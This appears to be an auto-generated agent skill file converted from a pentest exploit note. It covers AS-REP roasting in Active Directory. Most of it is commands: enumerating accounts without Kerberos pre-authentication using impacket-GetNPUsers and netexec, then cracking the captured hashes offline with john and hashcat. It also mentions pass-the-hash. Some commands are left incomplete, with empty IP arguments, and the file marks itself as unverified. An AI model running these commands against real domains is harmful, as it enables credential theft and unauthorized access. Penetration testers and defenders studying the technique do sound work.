---
id: challenge-as-rep-roasting-8a288a
name: as rep roasting
description: Lists users and passwords is not required Kerberos pre auth. Used for ASREPRoasting. If we find a password hash, crack it. Also, we can use it to Pass-The-Hash attack.
category: pwn
triggers: [as rep roasting, general, unknown, rep, roasting]
tools: [hashcat, john]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-bd66f5bd8db0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# as rep roasting

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-bd66f5bd8db0.json` (`TECH-3D42B0A151F7929B`)
**Source validation:** `imported`

## When to use

- as rep roasting
- general
- Unknown

## Steps

### 1. Exploit

Lists users and passwords is not required Kerberos pre auth. Used for ASREPRoasting. If we find a password hash, crack it. Also, we can use it to Pass-The-Hash attack.

```bash
impacket-GetNPUsers example.local/
impacket-GetNPUsers -dc-ip  example.local/ -no-pass -usersfile users.txt
impacket-GetNPUsers -dc-ip  example.local/ -no-pass -format hashcat

# Without authenticatino
netexec ldap  -u users.txt -p '' --asreproast output.txt
# With authentication
netexec ldap  -u username -p password --asreproast output.txt
```

### 2. Exploit (command 2)

Lists users and passwords is not required Kerberos pre auth. Used for ASREPRoasting. If we find a password hash, crack it. Also, we can use it to Pass-The-Hash attack.

```bash
john --format=krb5asrep --wordlist=wordlist.txt hash.txt
# or
hashcat -m 18200 -a 0  hash.txt wordlist.txt
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
